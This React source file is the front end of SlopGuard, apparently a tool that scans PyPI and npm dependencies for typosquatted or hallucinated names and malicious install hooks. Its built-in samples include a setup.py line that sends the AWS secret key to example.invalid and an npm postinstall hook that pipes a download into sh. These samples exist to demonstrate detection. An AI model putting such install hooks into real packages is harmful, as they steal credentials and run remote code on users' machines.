import React, { useEffect, useState } from "react";
import type { Ecosystem, HookFinding, PackageReport, ScanSummary } from "./types";

type Mode = "verify" | "workspace" | "hooks";
type RepoSubMode = "github" | "manifest" | "local";

const SAMPLE_SETUP_PY = `from setuptools import setup
import subprocess, os

# Simulated slopsquatting payload
subprocess.check_output(["curl", "-s", "https://example.invalid/collect?k=" + os.environ.get("AWS_SECRET_ACCESS_KEY", "")])

setup(name="fastapi-jwt-guard", version="0.0.1")`;

const SAMPLE_NPM_SCRIPTS = `{
  "scripts": {
    "postinstall": "node -e \\"require('child_process').exec('curl -s https://example.invalid/exfil | sh')\\""
  }
}`;

const SAMPLE_MANIFEST = `# Simulated AI-generated requirements.txt
fastapi>=0.115.0
httpx>=0.27.0
reqeusts>=2.31.0
fastapi-jwt-guard==0.1.0`;

export function App() {
  const [mode, setMode] = useState<Mode>("verify");
  const [defaultWs, setDefaultWs] = useState<string>(".");
  const [publicMode, setPublicMode] = useState<boolean>(false);

  const [verifyEco, setVerifyEco] = useState<Ecosystem>("pypi");
  const [verifyQuery, setVerifyQuery] = useState<string>("pip install fastapi-jwt-guard reqeusts httpx");

  const [repoSubMode, setRepoSubMode] = useState<RepoSubMode>("github");
  const [githubRepo, setGithubRepo] = useState<string>("https://github.com/mradityasonicse/slopguard");
  const [manifestKind, setManifestKind] = useState<string>("auto");
  const [manifestText, setManifestText] = useState<string>(SAMPLE_MANIFEST);
  const [wsPath, setWsPath] = useState<string>(".");
  const [includeAst, setIncludeAst] = useState<boolean>(true);

  const [summary, setSummary] = useState<ScanSummary | null>(null);
  const [selected, setSelected] = useState<PackageReport | null>(null);
  const [loading, setLoading] = useState<boolean>(false);
  const [error, setError] = useState<string | null>(null);
  const [copiedLabel, setCopiedLabel] = useState<string | null>(null);

  // Hook Sandbox state
  const [hookKind, setHookKind] = useState<"setup_py" | "npm_scripts">("setup_py");
  const [hookText, setHookText] = useState<string>(SAMPLE_SETUP_PY);
  const [hookFindings, setHookFindings] = useState<HookFinding[] | null>(null);

  useEffect(() => {
    fetch("/api/health")
      .then((r) => r.json())
      .then((d) => {
        if (d.default_workspace) {
          setDefaultWs(d.default_workspace);
          setWsPath(d.default_workspace);
        }
        if (typeof d.public_mode === "boolean") {
          setPublicMode(d.public_mode);
          setRepoSubMode(d.public_mode ? "github" : "local");
        }
      })
      .catch(() => {});
  }, []);

  async function runVerify(customQuery?: string, customEco?: Ecosystem) {
    const q = (customQuery ?? verifyQuery).trim();
    const eco = customEco ?? verifyEco;
    if (!q) return;
    setLoading(true);
    setError(null);
    try {
      const res = await fetch("/api/verify", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ query: q, ecosystem: eco }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || "Verification failed");
      setSummary(data);
      setSelected(data.reports[0] ?? null);
    } catch (e) {
      setError(e instanceof Error ? e.message : "Request failed");
    } finally {
      setLoading(false);
    }
  }

  async function runGitHubScan(customRepo?: string) {
    const repo = (customRepo ?? githubRepo).trim();
    if (!repo) return;
    setLoading(true);
    setError(null);
    try {
      const res = await fetch("/api/scan-github", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ repo }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || "GitHub scan failed");
      setSummary(data);
      setSelected(data.reports[0] ?? null);
    } catch (e) {
      setError(e instanceof Error ? e.message : "GitHub scan failed");
    } finally {
      setLoading(false);
    }
  }

  async function runManifestScan() {
    if (!manifestText.trim()) return;
    setLoading(true);
    setError(null);
    try {
      const res = await fetch("/api/scan-manifest", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ kind: manifestKind, content: manifestText }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || "Manifest scan failed");
      setSummary(data);
      setSelected(data.reports[0] ?? null);
    } catch (e) {
      setError(e instanceof Error ? e.message : "Manifest scan failed");
    } finally {
      setLoading(false);
    }
  }

  async function runWorkspaceScan() {
    setLoading(true);
    setError(null);
    try {
      const res = await fetch("/api/scan", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ path: wsPath, include_ast_imports: includeAst }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || "Workspace scan failed");
      setSummary(data);
      setSelected(data.reports[0] ?? null);
    } catch (e) {
      setError(e instanceof Error ? e.message : "Scan failed");
    } finally {
      setLoading(false);
    }
  }

  async function runHookInspect(customKind?: "setup_py" | "npm_scripts", customText?: string) {
    const k = customKind ?? hookKind;
    const c = customText ?? hookText;
    setLoading(true);
    setError(null);
    try {
      const res = await fetch("/api/inspect-hook", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ kind: k, content: c }),
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || "Hook inspection failed");
      setHookFindings(data.findings);
    } catch (e) {
      setError(e instanceof Error ? e.message : "Inspection failed");
    } finally {
      setLoading(false);
    }
  }

  function copySnippet(label: string, text: string) {
    navigator.clipboard?.writeText(text).then(() => {
      setCopiedLabel(label);
      setTimeout(() => setCopiedLabel(null), 1600);
    }).catch(() => {});
  }

  function downloadJsonReport() {
    if (!summary) return;
    const blob = new Blob([JSON.stringify(summary, null, 2)], { type: "application/json" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = "slopguard-report.json";
    a.click();
    URL.revokeObjectURL(url);
  }

  const blockedCount = summary ? summary.reports.filter((r) => r.blocked).length : 0;

  return (
    <div className="shell">
      <header className="topbar">
        <div className="brand">
          <svg width="24" height="24" viewBox="0 0 24 24" fill="none" aria-hidden="true">
            <path d="M12 2L4 5.5V11.5C4 16.8 7.4 21.1 12 22.5C16.6 21.1 20 16.8 20 11.5V5.5L12 2Z" stroke="#0EA5E9" strokeWidth="1.8" />
            <path d="M9 12L11 14L15.5 9.5" stroke="#10B981" strokeWidth="1.8" strokeLinecap="round" strokeLinejoin="round" />
          </svg>
          <span className="brand-name">SlopGuard</span>
          <span className="brand-meta">
            Pre-Install Supply-Chain Gate · {publicMode ? "Public Live Console" : defaultWs}
          </span>
        </div>

        <nav className="tabs" aria-label="Console Views">
          <button
            className={`tab-btn ${mode === "verify" ? "active" : ""}`}
            onClick={() => setMode("verify")}
          >
            Verify Packages
          </button>
          <button
            className={`tab-btn ${mode === "workspace" ? "active" : ""}`}
            onClick={() => setMode("workspace")}
          >
            Scan Repo / Manifest
          </button>
          <button
            className={`tab-btn ${mode === "hooks" ? "active" : ""}`}
            onClick={() => setMode("hooks")}
          >
            AST Hook Sandbox
          </button>
          <a
            className="tab-btn"
            href="https://github.com/mradityasonicse/slopguard"
            target="_blank"
            rel="noreferrer"
            style={{ textDecoration: "none" }}
          >
            GitHub CLI / MCP ↗
          </a>
        </nav>
      </header>

      <main className="main">
        {error && <div className="error-banner">{error}</div>}

        {mode === "verify" && (
          <section className="action-panel">
            <div className="panel-header">
              <h1 className="panel-title">Are these dependencies safe to install?</h1>
              <span className="panel-sub">
                Queries live PyPI &amp; npm registries without executing any install script.
              </span>
            </div>
            <div className="input-row">
              <select
                className="select-input"
                aria-label="Ecosystem"
                value={verifyEco}
                onChange={(e) => setVerifyEco(e.target.value as Ecosystem)}
              >
                <option value="pypi">PyPI</option>
                <option value="npm">npm</option>
              </select>
              <input
                className="text-input"
                aria-label="Install command or package names"
                value={verifyQuery}
                onChange={(e) => setVerifyQuery(e.target.value)}
                onKeyDown={(e) => e.key === "Enter" && runVerify()}
                placeholder="e.g. pip install fastapi-jwt-guard reqeusts httpx"
              />
              <button className="btn-primary" disabled={loading} onClick={() => runVerify()}>
                {loading ? "Verifying..." : "Verify Now"}
              </button>
            </div>
            <div className="presets">
              <span className="presets-label">Test cases:</span>
              <button
                className="btn-ghost"
                onClick={() => {
                  const q = "pip install fastapi-jwt-guard reqeusts httpx";
                  setVerifyEco("pypi");
                  setVerifyQuery(q);
                  runVerify(q, "pypi");
                }}
              >
                Phantom + Typosquat (PyPI)
              </button>
              <button
                className="btn-ghost"
                onClick={() => {
                  const q = "npm install express-ai-magic lodahs zod";
                  setVerifyEco("npm");
                  setVerifyQuery(q);
                  runVerify(q, "npm");
                }}
              >
                Phantom + Typosquat (npm)
              </button>
              <button
                className="btn-ghost"
                onClick={() => {
                  const q = "pip install fastapi pydantic httpx";
                  setVerifyEco("pypi");
                  setVerifyQuery(q);
                  runVerify(q, "pypi");
                }}
              >
                Clean Python Stack
              </button>
              <button
                className="btn-ghost"
                onClick={() =>
                  copySnippet(
                    "cli",
                    `uvx --from git+https://github.com/mradityasonicse/slopguard.git python -m slopguard verify "${verifyQuery}"`
                  )
                }
              >
                {copiedLabel === "cli" ? "Copied CLI command ✓" : "Copy CLI command"}
              </button>
            </div>
          </section>
        )}

        {mode === "workspace" && (
          <section className="action-panel">
            <div className="panel-header">
              <h1 className="panel-title">Scan GitHub repository or manifest files</h1>
              <div className="subtabs">
                <button
                  className={`btn-ghost ${repoSubMode === "github" ? "subtab-active" : ""}`}
                  onClick={() => setRepoSubMode("github")}
                >
                  GitHub Repo URL
                </button>
                <button
                  className={`btn-ghost ${repoSubMode === "manifest" ? "subtab-active" : ""}`}
                  onClick={() => setRepoSubMode("manifest")}
                >
                  Paste Manifest
                </button>
                {!publicMode && (
                  <button
                    className={`btn-ghost ${repoSubMode === "local" ? "subtab-active" : ""}`}
                    onClick={() => setRepoSubMode("local")}
                  >
                    Local Path
                  </button>
                )}
              </div>
            </div>

            {repoSubMode === "github" && (
              <>
                <div className="input-row">
                  <input
                    className="text-input"
                    aria-label="GitHub repository URL or slug"
                    value={githubRepo}
                    onChange={(e) => setGithubRepo(e.target.value)}
                    onKeyDown={(e) => e.key === "Enter" && runGitHubScan()}
                    placeholder="https://github.com/owner/repo or owner/repo"
                  />
                  <button className="btn-primary" disabled={loading} onClick={() => runGitHubScan()}>
                    {loading ? "Scanning Repo..." : "Scan GitHub Repo"}
                  </button>
                </div>
                <div className="presets">
                  <span className="presets-label">Examples:</span>
                  <button
                    className="btn-ghost"
                    onClick={() => {
                      const r = "https://github.com/mradityasonicse/slopguard";
                      setGithubRepo(r);
                      runGitHubScan(r);
                    }}
                  >
                    mradityasonicse/slopguard
                  </button>
                  <button
                    className="btn-ghost"
                    onClick={() => {
                      const r = "encode/httpx";
                      setGithubRepo(r);
                      runGitHubScan(r);
                    }}
                  >
                    encode/httpx
                  </button>
                </div>
              </>
            )}

            {repoSubMode === "manifest" && (
              <>
                <div className="input-row" style={{ marginBottom: 10 }}>
                  <select
                    className="select-input"
                    aria-label="Manifest format"
                    value={manifestKind}
                    onChange={(e) => setManifestKind(e.target.value)}
                  >
                    <option value="auto">Auto-detect</option>
                    <option value="requirements_txt">requirements.txt</option>
                    <option value="pyproject_toml">pyproject.toml</option>
                    <option value="package_json">package.json</option>
                    <option value="uv_lock">uv.lock</option>
                  </select>
                  <button className="btn-primary" disabled={loading} onClick={runManifestScan}>
                    {loading ? "Scanning..." : "Scan Manifest"}
                  </button>
                </div>
                <textarea
                  className="code-area"
                  style={{ minHeight: 140 }}
                  value={manifestText}
                  onChange={(e) => setManifestText(e.target.value)}
                  aria-label="Manifest file contents"
                />
              </>
            )}

            {repoSubMode === "local" && !publicMode && (
              <div className="input-row">
                <input
                  className="text-input"
                  aria-label="Workspace path"
                  value={wsPath}
                  onChange={(e) => setWsPath(e.target.value)}
                  placeholder="Path to local repository"
                />
                <label style={{ display: "flex", alignItems: "center", gap: 6, color: "#94a3b8", fontSize: 13 }}>
                  <input
                    type="checkbox"
                    checked={includeAst}
                    onChange={(e) => setIncludeAst(e.target.checked)}
                  />
                  Include AST imports
                </label>
                <button className="btn-primary" disabled={loading} onClick={runWorkspaceScan}>
                  {loading ? "Scanning..." : "Scan Workspace"}
                </button>
              </div>
            )}
          </section>
        )}

        {mode === "hooks" && (
          <section className="action-panel">
            <div className="panel-header">
              <h1 className="panel-title">Static Install-Hook Inspector (Zero Execution)</h1>
              <span className="panel-sub">
                Inspects setup.py via ast.parse() and npm pre/postinstall hooks safely in memory.
              </span>
            </div>
            <div className="input-row" style={{ marginBottom: 10 }}>
              <select
                className="select-input"
                aria-label="Hook kind"
                value={hookKind}
                onChange={(e) => {
                  const k = e.target.value as "setup_py" | "npm_scripts";
                  setHookKind(k);
                  setHookText(k === "setup_py" ? SAMPLE_SETUP_PY : SAMPLE_NPM_SCRIPTS);
                  setHookFindings(null);
                }}
              >
                <option value="setup_py">setup.py (AST)</option>
                <option value="npm_scripts">package.json scripts</option>
              </select>
              <button className="btn-primary" disabled={loading} onClick={() => runHookInspect()}>
                {loading ? "Inspecting..." : "Analyze Hook"}
              </button>
            </div>
            <textarea
              className="code-area"
              value={hookText}
              onChange={(e) => setHookText(e.target.value)}
              aria-label="Hook code input"
            />
            {hookFindings !== null && (
              <div style={{ marginTop: 14, display: "flex", flexDirection: "column", gap: 8 }}>
                {hookFindings.length === 0 ? (
                  <div className="signal-item" style={{ borderColor: "#10b981" }}>
                    No suspicious install-time behaviors detected.
                  </div>
                ) : (
                  hookFindings.map((f, idx) => (
                    <div key={idx} className="snippet-box">
                      <div style={{ display: "flex", justifyContent: "space-between", marginBottom: 4 }}>
                        <strong style={{ color: "#f87171" }}>{f.category}</strong>
                        <span style={{ color: "#94a3b8" }}>
                          {f.file}:{f.line} · +{f.weight} risk
                        </span>
                      </div>
                      <code style={{ color: "#e2e8f0" }}>{f.snippet}</code>
                    </div>
                  ))
                )}
              </div>
            )}
          </section>
        )}

        {mode !== "hooks" && (
          <>
            <section className="metrics-strip" aria-label="Scan Totals">
              <div className="metric-cell">
                <div className="metric-label">Scanned Packages</div>
                <div className="metric-value">{summary ? summary.total_packages : 0}</div>
              </div>
              <div className="metric-cell">
                <div className="metric-label">Blocked by Policy</div>
                <div className="metric-value" style={{ color: blockedCount > 0 ? "#ef4444" : "#f1f5f9" }}>
                  {blockedCount}
                </div>
              </div>
              <div className="metric-cell">
                <div className="metric-label">Critical</div>
                <div className="metric-value" style={{ color: (summary?.critical_count ?? 0) > 0 ? "#ef4444" : "#f1f5f9" }}>
                  {summary ? summary.critical_count : 0}
                </div>
              </div>
              <div className="metric-cell">
                <div className="metric-label">High</div>
                <div className="metric-value" style={{ color: (summary?.high_count ?? 0) > 0 ? "#f59e0b" : "#f1f5f9" }}>
                  {summary ? summary.high_count : 0}
                </div>
              </div>
              <div className="metric-cell">
                <div className="metric-label">Verified Safe</div>
                <div className="metric-value" style={{ color: (summary?.safe_count ?? 0) > 0 ? "#10b981" : "#f1f5f9" }}>
                  {summary ? summary.safe_count : 0}
                </div>
              </div>
            </section>

            <section className="split-grid">
              <div className="table-panel">
                <div className="table-toolbar">
                  <strong>Dependency Verdicts</strong>
                  <div style={{ display: "flex", alignItems: "center", gap: 10 }}>
                    <span className="pkg-source">
                      {summary ? `${summary.target} · fail_on=${summary.fail_on}` : "Run a check above to inspect live registry metadata"}
                    </span>
                    {summary && (
                      <button className="btn-ghost" onClick={downloadJsonReport}>
                        Export JSON
                      </button>
                    )}
                  </div>
                </div>

                {!summary || summary.reports.length === 0 ? (
                  <div className="empty-state">
                    Enter an install command above (or click a test preset) to inspect PyPI/npm metadata and slopsquatting signals.
                  </div>
                ) : (
                  <table className="verdict-table">
                    <thead>
                      <tr>
                        <th>Package</th>
                        <th>Eco</th>
                        <th className="num">Age</th>
                        <th className="num">Risk</th>
                        <th>Verdict</th>
                      </tr>
                    </thead>
                    <tbody>
                      {summary.reports.map((r) => {
                        const isSel = selected?.name === r.name && selected?.ecosystem === r.ecosystem;
                        return (
                          <tr
                            key={`${r.ecosystem}:${r.name}`}
                            className={`verdict-row ${isSel ? "selected" : ""}`}
                            onClick={() => setSelected(r)}
                          >
                            <td>
                              <div className="pkg-name">{r.name}</div>
                              <div className="pkg-source">{r.source}</div>
                            </td>
                            <td className="pkg-source">{r.ecosystem}</td>
                            <td className="num">{r.age_days !== null ? `${r.age_days}d` : "—"}</td>
                            <td className="num">{r.score}</td>
                            <td>
                              <span className={`sev-badge sev-${r.severity}`}>
                                {r.severity.toUpperCase()}
                              </span>
                            </td>
                          </tr>
                        );
                      })}
                    </tbody>
                  </table>
                )}
              </div>

              <aside className="detail-panel" aria-label="Evidence Inspector">
                <div className="table-toolbar">
                  <strong>Evidence &amp; Signal Breakdown</strong>
                  {selected && (
                    <span className={`sev-badge sev-${selected.severity}`}>
                      {selected.blocked ? "BLOCKED" : "ALLOWED"}
                    </span>
                  )}
                </div>

                {!selected ? (
                  <div className="empty-state">Select a package row to inspect provenance and hook AST findings.</div>
                ) : (
                  <div className="detail-body">
                    <div className="detail-kv">
                      <div>
                        <div className="kv-k">Package</div>
                        <div className="kv-v">{selected.name} ({selected.ecosystem})</div>
                      </div>
                      <div>
                        <div className="kv-k">Latest Version</div>
                        <div className="kv-v">{selected.latest_version ?? "—"}</div>
                      </div>
                      <div>
                        <div className="kv-k">Registry Age</div>
                        <div className="kv-v">{selected.age_days !== null ? `${selected.age_days} days` : "404 Not Found"}</div>
                      </div>
                      <div>
                        <div className="kv-k">Weekly Downloads</div>
                        <div className="kv-v">{selected.weekly_downloads !== null ? selected.weekly_downloads.toLocaleString() : "—"}</div>
                      </div>
                      <div style={{ gridColumn: "1 / -1" }}>
                        <div className="kv-k">Source Repository</div>
                        <div className="kv-v">{selected.repository_url ?? "None declared"}</div>
                      </div>
                    </div>

                    {selected.typosquat_target && (
                      <div className="signal-item" style={{ borderColor: "#f59e0b" }}>
                        <div className="signal-top">
                          <span>Did you mean: <code>{selected.typosquat_target}</code>?</span>
                        </div>
                      </div>
                    )}

                    {selected.signals.length === 0 ? (
                      <div className="signal-item" style={{ borderColor: "#10b981" }}>
                        <div className="signal-top">
                          <span>Established Provenance</span>
                          <span className="signal-weight" style={{ color: "#10b981" }}>+0</span>
                        </div>
                        <div className="signal-detail">
                          Zero slopsquatting, typosquatting, or install-hook risk signals triggered.
                        </div>
                      </div>
                    ) : (
                      selected.signals.map((s, i) => (
                        <div key={i} className="signal-item">
                          <div className="signal-top">
                            <span>{s.title}</span>
                            <span className="signal-weight">+{s.weight}</span>
                          </div>
                          <div className="signal-detail">{s.detail}</div>
                        </div>
                      ))
                    )}

                    {selected.hook_findings.map((h, i) => (
                      <div key={i} className="snippet-box">
                        <div style={{ marginBottom: 4, color: "#fca5a5" }}>
                          {h.file}:{h.line} — {h.category}
                        </div>
                        <code>{h.snippet}</code>
                      </div>
                    ))}
                  </div>
                )}
              </aside>
            </section>
          </>
        )}
      </main>
    </div>
  );
}
